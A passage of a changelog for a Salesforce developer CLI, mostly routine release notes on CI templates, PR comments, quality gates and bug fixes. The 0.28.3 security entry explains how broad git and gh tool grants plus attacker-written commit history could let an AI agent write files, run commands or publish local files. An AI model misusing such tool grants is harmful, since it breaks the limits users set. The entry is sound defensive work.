  failure. It also flags an `SFDX_AUTH_URL` secret (Refresh Token Rotation; warns, never fails),
  JWT certificate expiry and a certificate that does not match the key (`--cert <file>`), a half-set
  `SF_SCRATCH_SIGNUP_CONNECTED_APP` / `SF_SCRATCH_SIGNUP_CALLBACK_URL` pair, a Node outside the
  `^22.20.0 || >=24.5.0` range of Salesforce CLI 2.162.7 and later, and pipeline files that install
  a non-Salesforce sf plugin without allow-listing it. Secrets (including `SFDX_USERNAME`) are read
  by name and redacted from every result before any output is shortened. `--auth`, `--no-login` and
  `--json` are supported; the command exits 1 only when a check fails.

- **Scratch-org CI templates document the External Client App Dev Hub workaround** (U069). Each
  `sfdt ci init --type scratch` template (GitHub, GitLab, Azure, Bitbucket) now carries
  `SF_SCRATCH_SIGNUP_CONNECTED_APP=PlatformCLI` and
  `SF_SCRATCH_SIGNUP_CALLBACK_URL=http://localhost:1717/OauthRedirect`, commented out, on the
  scratch org create step, with a note on when to uncomment them: a Dev Hub authorised through an
  External Client App otherwise fails signup with error `C-1016`.
- **`sfdt scratch create` and `scratch pool fill` explain signup error `C-1016`** (U129). When the
  Dev Hub is authorised through an External Client App and signup fails, the error keeps sf's
  message and adds Salesforce's workaround, one variable per line:
  `SF_SCRATCH_SIGNUP_CONNECTED_APP=PlatformCLI` and
  `SF_SCRATCH_SIGNUP_CALLBACK_URL=http://localhost:1717/OauthRedirect`. This also covers older
  Salesforce CLI releases that do not print the hint themselves. If both variables are already
  set, it says so instead. Other create failures are unchanged.
- **`sfdt ci init` defaults to JWT** (U068). With neither `--auth` nor `ci.authMethod` set, the
  generated pipeline signs in with the JWT bearer flow, and `sfdt init` now writes
  `"ci": { "authMethod": "jwt" }`. A project whose config already says `"sfdx-url"` keeps it.
  `--auth sfdx-url` still works, but prints a warning (also in the `--json` result as `warnings`
  and in the generated file's header): an SFDX auth URL stores a refresh token, which can stop
  working once Refresh Token Rotation rotates it. It warns and does not refuse.

- **The sfdt Docker image carries Java and Python** (U073), so `sfdt quality` can run Code
  Analyzer's pmd, cpd and sfge engines (Java 11 or later) and its flow engine (Python 3.10 or
  later) inside the image and in GitLab and Bitbucket jobs that use `--runner docker`.
- **GitLab and Bitbucket `deploy` pipelines install Java and Python for the quality step** (U070).
  With the default `npx` runner the job image is `node`, which has no Java, so Code Analyzer's pmd,
  cpd and sfge engines could not run and the advisory step hid it. `sfdt ci init` now adds an
  `apt-get install default-jre-headless python3` line before `sfdt quality`; with `--runner docker`
  the sfdt image provides both.
- **`sfdt ci init --code-analyzer-action`** (U071). GitHub `deploy` workflows can also run
  Salesforce's official `forcedotcom/run-code-analyzer@v2` action beside sfdt's own SARIF upload:
  job summary, per-severity step outputs, a results artifact and a pull request review. The step
  installs the `code-analyzer` plugin first and adds `pull-requests: write` to the workflow
  permissions. Without the flag the generated workflow is unchanged.
- **`sfdt ci init --type scratch --snapshot <name>`** (U072) creates the pipeline's scratch org from
  a Dev Hub snapshot instead of the definition file (the Salesforce CLI refuses a snapshot together
  with the edition, features and settings a definition file sets, so none is passed, and
  `--definition-file` with `--snapshot` is refused). It is optional; without it the pipeline is
  unchanged. Generated JWT logins
  now set `SF_SKIP_SCRATCH_ORG_CHECK=true`, which skips the Salesforce CLI's post-login scratch org
  check (the org a pipeline logs in to is never a scratch org) for a faster login.
- **PR comments on GitLab, Azure DevOps and Bitbucket** (U056). `sfdt pr comment`, `deploy --smart
  --pr-comment` and `agent-test --pr-comment` now post on the four git hosts `sfdt ci init` supports:
  GitHub through `gh` as before, GitLab merge request notes (`SFDT_GITLAB_TOKEN`, since
  `CI_JOB_TOKEN` cannot write notes), Azure DevOps pull request threads (the job's
  `System.AccessToken`) and Bitbucket Cloud pull request comments (`SFDT_BITBUCKET_TOKEN`). The host
  is detected from the CI job or chosen with `--host`. Bodies are redacted, only `https` API URLs
  are used, redirects are refused, and errors carry the HTTP status only.
- **Deploy, test, coverage and quality PR summaries, one comment per type** (U057). `sfdt pr comment
  --type` now also takes `deploy` (saved by every `sfdt deploy --smart` run), `test` (the newest
  `sf apex run test --json` result, with the parallel batches of one `sfdt test` run added up and
  any unreadable batch named, never reported as passed), `coverage` (saved by `sfdt coverage`) and `quality` (saved by
  `sfdt quality --gate`). A `--type` comment and the `deploy --smart --pr-comment` comment are
  sticky: the next run updates the comment instead of adding one. `--sticky-key` makes a `--body` or
  `--file` comment sticky, and `--no-sticky` restores one new comment per run. MCP `sfdt_pr_comment`
  takes the new types. A relative `logDir` is read and written under the project root, where
  `sfdt test` writes its results, whatever directory the command runs from.
- **`sfdt quality --gate`: a delta quality gate** (G17). It runs Code Analyzer v5 on the files changed
  against `--base` inside the package directories, compares the violations with a committed baseline
  (`.sfdt/quality-baseline.json`, written with `--update-baseline`, whose summary says the baseline
  was updated rather than "passed") and fails only on violations
  that are new and at or above `--severity-threshold` (default 3, Moderate). Violations match on
  engine, rule, file and message, so moved code is not new, and a renamed file's baseline entries
  follow it to the new path. A scan that cannot run fails the gate. Package directories written as
  `./force-app`, `force-app/`, `.\force-app` or `.` match the changed files, a project in a
  subdirectory of its git repository reads only its own changes, and a package directory outside
  the project root is refused instead of skipped.
  The result is joined with the Flow findings of the changed flows and the latest Apex test coverage
  in `logs/quality-gate-latest.json`; `--pr-comment` (or `sfdt pr comment --type quality`) posts it
  on GitHub, GitLab, Azure DevOps or Bitbucket.
- **`sfdt ci init --type deploy --pr-comment`** (U058). The generated validation pipeline posts its
  result on the pull request through `sfdt deploy --smart --pr-comment`, with the wiring each provider
  needs: the job token on GitHub (`GH_TOKEN`, `pull-requests: write`) and Azure DevOps
  (`SYSTEM_ACCESSTOKEN`), and a documented `SFDT_GITLAB_TOKEN` or `SFDT_BITBUCKET_TOKEN` variable on
  GitLab and Bitbucket. Off by default. On GitHub the PR number now comes from `GITHUB_REF` in
  pull request workflows, where the checkout is a detached merge commit.
- **The sfdt Docker image is rebuilt weekly** (U074). A scheduled run of the publish workflow
  rebuilds the latest published release with the current Salesforce CLI, which Salesforce ships
  weekly and supports only in its latest version. The CLI version is a build argument
  (`SF_CLI_VERSION`), so a new CLI release is never hidden behind a cached layer.
- **`sfdt doctor` checks what sfdt depends on.** It now probes the `sf` capabilities sfdt relies
  on (`sf org auth show-access-token`, `sf agent test run`, the Code Analyzer v5 plugin) by listing
  them, without installing or running anything, and warns with the fix when one is missing. When
  the CLI itself looks broken it points to `sf doctor`. It also warns when the running Node.js is
  below the Salesforce CLI's own floor (22.20, or 24.5 on the 24 line), which sfdt's own 22.15
  floor does not catch (a version between the supported lines, such as 23.x, is reported as outside
  the range). The `sf` listings deliver their result within the org check's five-second budget,
  even when `sf` does not stop when asked, and report a timeout as a warning; on a timeout doctor
  stops waiting for them, so they do not keep it running after the report (a process that `sf`
  itself started may outlive doctor briefly). All of these are warnings; none fails the command.
- **`sfdt rollback` is called what it is: redeploy previous manifest.** The command name stays, but
  its help, `docs/USAGE.md`, the `sfdt_rollback` MCP tool description and the `sf-deploy` and
  `sfdt-cli` skills now say that it deploys an archived `package.xml`, does not restore earlier
  content and does not undo later deploys. The README and `sfdt-cli` skill introductions, the
  `docs/MCP.md` heading ("Deployment & Redeploy") and the deployment assistant's missing-snapshot
  warning no longer list rollback as a capability.
- **`sfdt rollback` has `--manifest <path>` and `--confirm-org <alias>`.** The MCP tool `sfdt_rollback`
  takes `org`, `manifest` and `confirmOrg`; before, it could not name an org at all.
- **`sfdt rollback` passes an explicit `--test-level`:** `RunLocalTests` for production,
  `NoTestRun` for a sandbox or scratch org (as listed by `sf org list --json`).

### Removed

- **The bundled Salesforce MCP client and the `mcp.enabled` / `mcp.salesforce.*` config keys**
  (U153, DEC-20). The client started `sf mcp start`, which is not a Salesforce CLI command, and its
  work-item tool patterns called tools of a different Salesforce server with the wrong argument
  name, so the DevOps Center pipeline and work-item context in the dashboard AI chat was always empty.
  The chat no longer tries to load it, the Settings page no longer shows the "DevOps Center MCP"
  section, and `mcp.salesforce.command` / `args` are gone from the config-trust checks. The
  `sfdt mcp` server and `mcp.parking.*` are unchanged. An existing `.sfdt/config.json` that still
  sets `mcp.enabled` or `mcp.salesforce` keeps loading: sfdt ignores the keys and prints a warning
  naming them; delete them from the file to silence it.
- **`sfdt init` no longer asks "Enable Salesforce DevOps Center MCP integration?"** (U180). The
  question started `sf mcp start`, which is not a Salesforce CLI command. New `.sfdt/config.json`
  files no longer get `mcp.enabled` or `mcp.salesforce`; `mcp.parking` is unchanged.

### Fixed

- **`sfdt monitor deprecated-api` reads the API versions it reports on** (U113). It warned
  "legacy/deprecated API traffic" whenever an API Total Usage log existed, but that log records
  every API call, so any org with API traffic got the warning. It now downloads each log
  (`sf api request rest`), counts the calls by `API_VERSION` and warns only for calls on API 30.0
  and below (retired) or 31.0-40.0 (deprecated, failing from Summer '28), one finding per version
  with its call count. It queries daily logs only (falling back to any interval when the org has
  none), and the summary always says how many days of the window were read ("covering 1 of the
  last 7 days"). It is a warning that says so, never `ok`, when something that exists was not
  read: a log that cannot be downloaded, comes back as a redirect or an HTML page, has no
  `API_VERSION` column, is larger than 32 MB (skipped and named) or has a `LogDate` that cannot
  be read (named), a query result that cannot be read (it used to read as "no logs"), and the
  50-log limit. A day of the window with no log is not a warning: orgs without Event Monitoring
  keep one day of these logs, so there an `ok` covers one day and the summary says so. With no
  log at all the check is `ok` and says that nothing was read. The findings change shape:
  `{ name, version, calls, band }` instead of `{ date, bytes }`.
- **The MCP tool `sfdt_validate` validates** (U002). It ran `sfdt deploy --dry-run`, which only
  printed the plan and exited 0: nothing was validated, no job id came back, and the tool still
  reported success. It now runs `sf project deploy validate` (check-only, nothing is deployed)
  through the deployment assistant's non-interactive flow and returns `validated` and the
  validation `jobId` next to `exitCode`, `stdout` and `stderr`. Preflight is still not run by
  this tool. `sfdt deploy` run without a terminal and with `SFDT_DRY_RUN=true` in its environment
  (the path this tool uses) now says "Validation completed" or "Validation failed" instead of
  "Deployment completed successfully" or "Deployment failed", and writes no deploy log. A dry run
  can no longer reach a deployment: the tool (and `sfdt_deploy` with `dryRun`) blanks
  `SFDT_DEPLOY_SOURCE_DIR` and `SFDT_VALIDATION_JOB_ID`, so a value exported where the server runs
  cannot redirect it. With `SFDT_DRY_RUN=true` the deployment assistant validates a source
  directory (`sf project deploy validate --source-dir`) instead of running `sf project deploy
  start` (this also fixes the dashboard's validate of a source directory), and its interactive
  menu refuses to run; `sfdt deploy --smart` validates and `sfdt deploy --managed` refuses.
  `SFDT_DRY_RUN` is read by one rule wherever it is read (`sfdt deploy`, the deployment assistant
  and the test-stub generator): `true`, `1` and `yes` are a dry run, `false`, `0`, `no` and unset
  are not, in any letter case, and any other value stops the command with a message before it
  runs `sf`. Before, only the exact value `true` was a dry run, so `SFDT_DRY_RUN=TRUE` or `=1`
  deployed. The variable is now documented in `docs/ENV-VARS.md`, with the commands that read it.
  The coverage of a validation is read again: the deployment assistant parsed `sf project deploy
  report --json` with `sf`'s stderr mixed in, so the line `sf` prints there (an update notice, for
  example) came before the JSON and every validation (this tool, the dashboard, `sfdt deploy`)
  said "Could not parse code coverage" and went on with coverage unverified. Only stdout is parsed
  now, so the figure is checked against `deployment.coverageThreshold`; `sf`'s stderr is shown
  when the report fails or has no coverage figure. The JSON report is read first (when `jq` is
  installed), and the text report only when the JSON gives no figure. In either report the figure
  is the whole-number part of the coverage as reported (`87.5%` is 87, never 5; `100.0%` is 100;
  1000 lines with 251 uncovered, 74.9%, is 74), and it is read only when that is from 1 to 100.
  No figure comes from an empty stdout, two JSON documents, a figure under 1% (`0%` included), a
  negative figure, a figure over 100 (`100.5%` included, which is never cut down to 100), a line
  count that is negative, fractional, not a number, missing or null, or a class with more
  uncovered lines than lines, even when other classes bring the total back between 0 and 100. A
  figure in the text report with a minus sign in front or run into other characters, such as
  `1,100%`, is not read in part. Line counts sent as strings of digits are read. When neither
  report gives a figure, the check takes the "Could not parse code coverage" path and does not
  pass the threshold check, as a 0% report did before. A decimal
  `deployment.coverageThreshold` is compared rounded up: `87.5` needs 88%, so a report of 87.9%,
  read as 87, fails it. A threshold that is not a number written in digits stops
  the coverage check with an error before the report is fetched, instead of passing it.
- **The preflight coverage gate reads real coverage** (U034). With `deployment.preflight.enforceTests`
  on, preflight ran `sf apex run test` without `--code-coverage`; the Salesforce CLI reports
  `orgWideCoverage` only when coverage is requested, so the gate read 0% and failed under any
  positive threshold. The run now passes `--code-coverage` (it takes longer, as the coverage is
  computed), and a run that still reports no coverage figure is a warning instead of 0% and a
  failure. Only the JSON `sf` prints on stdout is read: the line it prints on stderr (an update
  notice, for example) no longer makes the result unreadable, and output that is not JSON is
  recorded as a failed test run with `sf`'s stderr shown, instead of stopping preflight with no
  summary.
- **`sfdt smoke` reads test results and finds key classes again** (U037, U038). The script read
  lowercase `fullName`, `outcome` and `message`; `sf apex run test --json` returns `FullName`,
  `Outcome` and `Message`, so every test was recorded as failed with outcome Unknown, even when the
  run passed. It now reads the capitalised keys, and reads the result whatever the exit code (`sf`
  exits 100 when a test fails), so a failing test is named with its message. The key-class check
  called `sf apex list`, which is not a Salesforce CLI command, so every class in
  `deployment.keyClasses` was reported missing; it now uses `sf org list metadata --metadata-type
  ApexClass` and matches `fullName`. A class list that cannot be read fails as "Key class check".
  Only the JSON `sf` prints on stdout is read, so the line it prints on stderr (an update notice,
  for example) no longer turns a passing run into "returned no test results"; `sf`'s stderr is
  shown when no result comes back.
- **The dashboard no longer reports a Code Analyzer scan with violations as PASS** (U087). Code
  Analyzer v5 writes its JSON results indented over many lines; the dashboard parser tested each
  line on its own, found no result and returned PASS with zero violations. `code-analyzer.sh` now
  prints the results on one line (`jq -c`), the parser also reads an indented result, and output
  with no result is recorded as SKIPPED ("no Code Analyzer result found in the scan output"), never
  as PASS. A results file that is not valid JSON is reported as a skipped scan.
- **`sfdt agent-test` grades the result, not the exit code** (U082, U083). `sf agent test run`
  exits 0 when assertions fail (it exits 1 only for test cases that could not run), so without
  `--threshold` sfdt printed "Agent tests passed" while tests failed. The run is now always graded
  from the parsed `--json` result, with a default threshold of 100% (every case must pass); a zero
  exit code with no result to grade fails, and a non-zero one fails whatever the pass rate, with
  `--threshold` too (before, a run that cleared `--threshold` passed despite a non-zero exit). A run still going when `--wait` ends (status
  `IN_PROGRESS`), or one with a run id and no test cases, fails as unfinished and prints the run id
  and `sf agent test resume --job-id <id> --target-org <org>`; before, it passed without
  `--threshold` and said "no parseable test results" with it. The latency metric, which `sf` never
  fails, no longer fails a case, and scorer statuses are compared case-insensitively, as `sf` does.
- **Quick deploy no longer cancels itself and reports success** (U005). In a non-interactive run
  (CI, the dashboard's Quick Deploy, MCP `sfdt_quick_deploy`) the "Are you sure?" prompt read an
  empty reply, printed "Quick deploy cancelled", returned success, and the manifest was archived and
  `deploy-success` was sent although nothing was promoted. A non-interactive run now skips the
  prompt, as the full deployment already did, and promotes the job. The manifest is archived and
  `deploy-success` is sent only after `sf project deploy quick` succeeds. A cancelled prompt, a
  missing job id and a failed promotion now end the run with exit code 1 (a cancel used to exit 0).
- **`sfdt drift` reports drift again** (U021). The Salesforce CLI's `sf project retrieve preview
  --json` returns an object of `toRetrieve`, `toDelete`, `conflicts` and `ignored` arrays; the
  script expected a list, its filter failed silently and every run said the org was in sync. It now
  reads those arrays: changed in the org is Modified (Added when no local file backs it), deleted in
  the org is Deleted, and conflicts are listed apart and recorded as Modified. Files matched by
  `.forceignore` are counted, not reported as drift. Output the script cannot read now fails the
  command instead of reporting a clean org: a non-zero exit code or `status`, a result in which
  `toRetrieve`, `toDelete` or `conflicts` is not an array, and a component without a `fullName`
  are errors. Only the JSON `sf` prints on stdout is read: the line
  it prints on stderr (an update notice, for example) no longer makes the result unreadable, and
  is shown when the command fails. What reads `logs/drift-latest.json` or the script's
  component markers (the dashboard, the MCP `sfdt_drift` tool, the Chrome drift tool) now receives
  these components. The snapshot (and so `sfdt drift --json`, `sfdt_drift` and the bridge) lists
  every component whatever categories the preview fills: it used to come back with
  `"components":[]` next to `"status":"drift"` whenever nothing was deleted in the org, the usual
  case, because an empty last category failed the step that builds the list. A list that cannot
  be built now fails the run instead of being written empty. A dashboard drift run that exits non-zero is recorded with status `error`
  instead of `clean`, and the Drift page, the Logs page and the dashboard card say the check
  failed and drift is unknown. They also count components recorded as Added, Modified or Deleted as drifted (they
  counted only `drift`, so they said Clean), and say Clean only after a check ran. The bridge
  `drift` kind (the Chrome Drift Check tool, over HTTP or the native host) reads `status` and
  `components` from the snapshot's `data`, where they are written; it read top-level keys that
  were never written, so it returned no components and no status. A failed run reaches it as
  `driftStatus: "error"` with an `error` message.

- **`sfdt data delete` deletes again** (U125, U164). It passed `--query` to `sf data delete bulk`,
  which has no such flag, so every object failed and nothing was deleted (the `sfdt_data_delete`
  MCP tool too). Each query now exports the matching record Ids with `sf data export bulk` to a
  temporary CSV and deletes them with `sf data delete bulk --file`; both wait for their job
  (`config.data.bulk.waitMinutes`). A fully deleted object reports `matched`, `deleted`, `failed`
  and `jobId`; when Salesforce rejects records, sf exits 1 and reports only the job id, so the
  object is an error with `matched`, `jobId` and sf's message (`sf data bulk results --job-id <id>`
  lists the records). An export or delete that does not report its record counts is an error, and the
  command now exits 1 when any query failed or was skipped, as `sfdt data load` does. The
  confirmation prompt names the object each query deletes from, read from the top-level `FROM` as
  the delete reads it (for `SELECT Id, (SELECT Id FROM Contacts) FROM Account` it named Contacts
  while the delete removed Accounts), and lists the queries that will be skipped with the reason;
  a skipped query in the result carries that `reason`. Only a plain SELECT of records from one
  object is rewritten to `SELECT Id` with its `FROM` clause, filters, `ORDER BY`, `LIMIT` and
  `OFFSET` as written; any other query is skipped, because the rewrite could delete more records
  than the query returns. Skipped are: an aggregate or grouping function (`COUNT`,
  `COUNT_DISTINCT`, `SUM`, `AVG`, `MIN`, `MAX`, `GROUPING`) anywhere in the select list, also
  inside another function (`SELECT FORMAT(SUM(Amount)) FROM Opportunity`) or a child subquery; a
  `GROUP BY` or `HAVING` outside parentheses; a select-list function other than `toLabel`,
  `FORMAT`, `convertCurrency`, `convertTimezone`, `FIELDS`, `DISTANCE` and `GEOLOCATION`; a select
  list that is empty or holds anything besides field names, those functions, child subqueries and
  `TYPEOF … END` (`SELECT *`, for example); a comment marker (`/*`, `*/`, `//`, `--`) outside a
  string literal; a `FROM` clause with a second object, with text after the object that is
  neither an alias nor a clause, or a second top-level `FROM`; and text that cannot be read as
  SOQL (not a SELECT with a top-level `FROM <object>`, not a string, an unclosed string literal,
  unbalanced parentheses, a control character, or a character outside a string literal other than
  letters, digits, whitespace and `_ . , ( ) = ! < > + - :`). `docs/USAGE.md` has the list with
  examples. A delete that processed fewer records than the export matched is an error.
- **`sfdt data load --async` queues the jobs** (U126). It passed `--async` to `sf data import bulk`
  and `sf data upsert bulk`, which have no such flag, so the run was refused. It now leaves out
  `--wait`, which is how sf queues a job, and each operation reports `status: "queued"`, its
  `jobId` and the command that resumes it (`sf data import resume --job-id <id>` or
  `sf data upsert resume --job-id <id>`). A queued job whose id sf did not print is an error.
- **`sfdt events tail` sends a real access token again** (U140, U162). It took the access token from
  `sf org display --json`, which only returns a `[REDACTED] Use 'sf org auth show-access-token' to
  view` text, so the CometD handshake (also behind the MCP events tools) sent that text as the
  token. The token now comes from `sf org auth show-access-token --json --no-prompt`; a reply
  without a usable token is an error naming the org, and sf's own error message is passed on when
  the lookup fails.
  A live org now accepts the handshake. Subscribing still fails there with `403::Unknown client`,
  because the streaming client does not send back the cookies the org sets at the handshake; that
  is a separate defect and is not fixed here.
- **`sfdt deploy --smart --dry-run` works when no tests are needed** (U001). When the delta
  changed no Apex, triggers or flows on a non-production org, it passed `--test-level NoTestRun`
  to `sf project deploy validate`, which only accepts `RunAllTestsInOrg`, `RunLocalTests`,
  `RunSpecifiedTests` and `RunRelevantTests`, so the validation failed. That case now runs
  `sf project deploy start --dry-run --test-level NoTestRun`; the AI fix loop's re-check follows
  the same rule. Validations that run tests still use `sf project deploy validate`.
- **An incremental `sfdt pull` keeps the rest of the cache** (U016). The CLI and the dashboard
  passed only the retrieved delta to the cache update, which then deleted every cached row of
  those types that was not in the delta, so the next pull retrieved them all again. Retrieved rows
  are now upserted, and rows are pruned only against the org's full fresh listing (a component the
  org no longer has).
- **Two `sfdt pull` menu entries no longer fail on an unknown flag** (U017, U018). "Preview changes
  only" passed `--source-dir` to `sf project retrieve preview`, which has no such flag; it now runs
  `sf project retrieve preview --target-org <org>`. "Pull with verbose output" passed `--verbose` to
  `sf project retrieve start`, which has no such flag either; the flag is gone and the entry is now
  called "Retrieve the package directories (no cache)", which is what it does.
- **`sfdt test --class-names` runs only the named classes** (U076). With `testConfig.testLevel`
  set to `RunLocalTests` or `RunAllTestsInOrg`, the runner took its whole-org shortcut and ignored
  the class list (also the VS Code "Run this test class" CodeLens, which uses it). `--class-names`
  now sets `RunSpecifiedTests` for that run. The class-list runner also wrote sf's stderr into each
  batch's JSON file, and the warning sf prints there on every call made the file unparseable, so
  such a run reported "No tests ran"; stderr now goes to a separate file and is printed when a
  batch fails.
- **AI test-failure analysis can run the test commands, and never prompts in CI** (U079). The agent
  was granted `Bash(sf apex test:*)`, a command that does not exist, so it could not run
  `sf apex run test` or `sf apex get test`; it now has those two. The "Analyze failures with AI?"
  prompt (after `sfdt test` and `sfdt test --logic`) is skipped, with the analysis, when the run is
  non-interactive (no terminal or `SFDT_NON_INTERACTIVE=true`).
- **VS Code extension: the org tint keeps your own workspace colours** (U174). It replaced the
  whole workspace `workbench.colorCustomizations` on every view refresh, and deleted it with the
  tint off. The tint keys are now merged in, and only the keys the extension wrote are removed; a
  tint left by an earlier version is removed only when all five of its keys are still there with
  the tint's colours, so a first refresh never takes single user keys that match a tint colour.
- **`sfdt rollback` candidates.** `*-destructiveChanges.xml` files archived next to the manifests are
  no longer offered or auto-selected (redeploying one as a `package.xml` was wrong), and manifests
  are ordered by deploy time, not by a version sort of their file names; manifests with the same
  deploy time (a shallow clone) are ordered by `sort -V` on their paths, so `package-1.9.xml` precedes
  `package-1.9.1.xml`, which precedes `package-1.10.xml` (the same for `rl-<version>-package.xml`), and
  `source-dir-*` snapshots follow their timestamp. Tied files of different naming forms are ordered by
  name (`package-`, `rl-`, `source-dir-`), not by when they were deployed.
  A `*destructiveChanges*.xml` file named with `--manifest` is refused.
- **`sfdt rollback` to production needs a named confirmation when non-interactive.** The run
  refuses unless `--confirm-org` repeats the org alias. Sandbox status is read from `sf org list --json`
  (`sf org display` never returns it); sandboxes and scratch orgs need no confirmation, and an org
  that is not listed as one, or whose status cannot be read, counts as production. The dashboard
  no longer takes `SFDT_CONFIRM_ORG` or `SFDT_ROLLBACK_MANIFEST` from its environment.

- **Agent skills and docs name current Salesforce CLI commands.** `sf-deploy` and `sf-test`
  use `sf apex run test` (was the retired `sf apex test run`); `sf-flow-review` falls back to
  `sf code-analyzer run --rule-selector flow` instead of the community `sf flow scan` plugin;
  `sf-pmd-scan` drops the `sf scanner` trigger and tells agents to call `sf code-analyzer run`
  directly for findings, because `sfdt quality` does not yet print or gate on violations;
  `sf-scratch-org` checks allocations with `sf org list limits`; `sfdt-cli` names
  `sf data export tree` and `sf data import tree` and no longer advertises `sfdt data delete`.
  `docs/USAGE.md` uses `sf project deploy start`, `sfdt init` suggests
  `sf template generate project`, and `docs/MCP.md` states the pinned SDK (`~1.32.1`) and the
  current Claude Code setup (`claude mcp add`, `.mcp.json`).
- **One default for the Salesforce API version.** When a project declares no
  `sourceApiVersion`, every surface now falls back to the newest version in the API-version
  registry that is generally available today (68.0 for Winter '27), from one place
  (`src/lib/api-version-default.js`). Before, the fallbacks were hard-coded and two to six
  releases old: 63.0 in `sfdt manifest`, `sfdt compare --output`, `sfdt deploy --smart`, release
  manifests, the dashboard's manifest builder and the bridge's `manifest.render`; 62.0 in the
  deployment assistant, `sfdt record` and the `sfdt events` CometD session; 64.0 in
  `sfdt soql plan`. `SFDT_API_VERSION` is now always set for scripts, and
  `scripts/lib/api-version.sh` gives a script run outside the CLI the same value.
- **Flow quality scores against a current version.** `@sfdt/flow-core`'s outdated-API-version
  rule measured flows against a fixed 65; its default is now the GA release's version
  (`expectedGaApiVersion()`). The dashboard's `/api/flow/quality` and the bridge's `quality`
  call now pass the project's `sourceApiVersion`, as `sfdt flow scan` already did.
- **API-version registry:** the v68 (Winter '27) Flow and LWC lists are filled. Flow: the
  `UserMode` run mode and the End, node-group and Start-element data-lookup elements. LWC: no
  version-specific changes at 68.0. The Spring '27 (API 69.0) entry follows once Salesforce's
  release notes confirm the number.
- **PR comment tables keep their columns when a value ends in a backslash.** A Code Analyzer
  message, test failure or file name ending in `\` turned the escaped column separator after it
  into a real one, so the row shifted. Backslashes are now escaped too.
- **`sfdt audit retirements` checks a CI file through the handle it reads it from.** The check and
  the read could see two different files; a symlink is now refused when the file is opened, and a
  FIFO named like a CI file is skipped instead of blocking the scan.

## [0.28.4] - 2026-12-14

Dependency maintenance release. No new commands, flags, MCP tools or config keys.

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.28.4**. `@sfdt/flow-core` stays at
> **0.16.0**. The Chrome extension (**0.17.0**) and the VS Code extension (**0.7.1**) are not
> re-released.

### Changed

- **Runtime dependencies updated:** `inquirer` 14.2.5 → 14.3.1 (range now `>=14.2.3 <14.4.0`;
  14.3.1 restores the `^22.13.0` Node range that 14.3.0 dropped, so Node 22.15 stays
  installable), `express-rate-limit` 8.7.6, `glob` 15.0.3, `minimatch` 11.0.13, `lru-cache`
  11.6.0, `nodemailer` 10.6.6. `@sfdt/plugin`: `@oclif/core` 5.1.17.

### Security

- **Development-only dependency advisories cleared** (none ship in the published packages):
  `css-what` 8.1.0, `terser` 5.51.4 (override; `@node-minify/terser` pins an older exact
  version), and `minimatch` 11 for `@vscode/vsce` (override; vsce 4.1.1 still declares `^10`
  and no patched 10.x exists).

## [0.28.3] - 2026-12-02

Security release: the AI flows that read commit history no longer give the model tools that can
write files or run commands. No new commands, flags, MCP tools or config keys.

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.28.3**. `@sfdt/flow-core` stays at
> **0.16.0**. The Chrome extension (**0.17.0**) and the VS Code extension (**0.7.1**) are not
> re-released.

### Security

- **AI changelog and release-notes generation no longer grant the model `git log` or
  `git diff`.** Both commands accept `--output=<file>`, so the grant amounted to a file write,
  and the text the model reads in these flows is commit history, which in a cloned repository
  is written by whoever authored the commits. `sfdt changelog generate`, `sfdt release` and the
  two dashboard routes now gather the history themselves for every provider and pass it in the
  prompt, as they already did for the HTTP provider; the model keeps `Read` only. Release notes
  are written from the log and its `--stat` summary rather than a model-run diff.
- **The deploy assistant's "Create PR with Claude" option no longer grants the model `git` and
  `gh`.** It passed `--allowedTools "Bash(git*),Bash(gh*)"`, which covers file writes, command
  execution through git aliases, and publishing local files with `gh`. The script now gathers
  the commit list itself, asks the model for the PR body only (with no tools), shows that body
  for confirmation, and runs `git push` and `gh pr create` itself.

### Changed

- **Dependencies:** `hono` → 4.13.23 and `@hono/node-server` → 2.1.11 (transitive, through
  `@modelcontextprotocol/sdk`); `glob` 14 → 15. The options sfdt passes to `glob` are unchanged
  in 15, and its Node engine range (`20 || >=22`) still covers sfdt's.

## [0.28.2] - 2026-12-01

Bundled-skill corrections and dependency security updates. No new commands, flags, MCP tools or
config keys.

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.28.2**. `@sfdt/flow-core` stays at
> **0.16.0**. The Chrome extension (**0.17.0**) and the VS Code extension (**0.7.1**) are not
> re-released.

### Security

- **`cross-spawn` 7.0.6 → 7.1.2.** Clears the critical advisory GHSA-ghv9-86vm-4v8m (command
  injection on Windows when spawning batch files). It reaches the CLI through `execa` and
  `@modelcontextprotocol/sdk`.
- **`minimatch` → 11.0.10** in the production tree (the copies under `@oclif/core` and `glob`).
  Clears GHSA-cf2h-pxjq-68xw (quadratic compile time for long wildcard patterns) and
  GHSA-hqmv-qgp3-jx75.
- **`@hono/node-server` 2.1.5 → 2.1.8** and **`glob` 14.0.4 → 14.0.6**, both clearing open
  advisories.

### Changed

- **Bundled skills audited against Anthropic's skill authoring guidance.** Every skill now
  has a third-person description that says what it does, when to use it, and which sibling
  skill owns the neighbouring job. Every skill ends with a `Next steps` handoff to the
  related skill. The descriptions no longer assume one specific project, and paths now point
  at `sfdx-project.json` `packageDirectories`. The over-broad triggers `component`, `query`,
  `SELECT`, `security review`, `deploy salesforce` and `org audit` were removed.
- **`sf-deploy` adds a production gate.** It checks `isSandbox` before every deploy,
  requires validate → quick-deploy, and asks for explicit confirmation before destructive
  changes or rollback against production. `sf-data` and `sf-scratch-org` now warn before
  bulk delete, anonymous Apex, `--ignore-conflicts`, and `--no-prompt`.
- **Dependency updates.** `ora` 9 → 10 (the terminal spinner; no change to output), plus routine
  patch and minor updates to `express-rate-limit`, `nodemailer`, `@oclif/core` and `d3`.
- **`inquirer` is held below 14.3.0.** 14.3.0 and its prompt packages require Node
  `^22.22.2 || ^24.15.0 || >=26.0.0`, which would stop `engine-strict` installs on Node versions
  this CLI supports (>= 22.15.0). The range is now `>=14.2.3 <14.3.0`, and `check:node` fails if
  any locked production dependency excludes the advertised minimum.

### Fixed

- **`sf-pmd-scan`**: Code Analyzer v5 rule selectors are bare tokens (`pmd`, `"1,2"`,
  `pmd:Security`), not `engine=pmd` / `severity=1,2`. Rule listing uses
  `sf code-analyzer rules --rule-selector …`. The nonexistent `--version` flag is gone.
  Changed-file scans diff against `origin/main` and skip deleted files.
- **Skill accuracy fixes:**
  - `sf-test` uses the `Assert` class in its templates and states the coverage rules
    correctly (75% org-wide, plus per-class coverage under `RunSpecifiedTests`).
  - `sf-deploy`'s test-level table no longer claims `RunLocalTests` is the only production
    option.
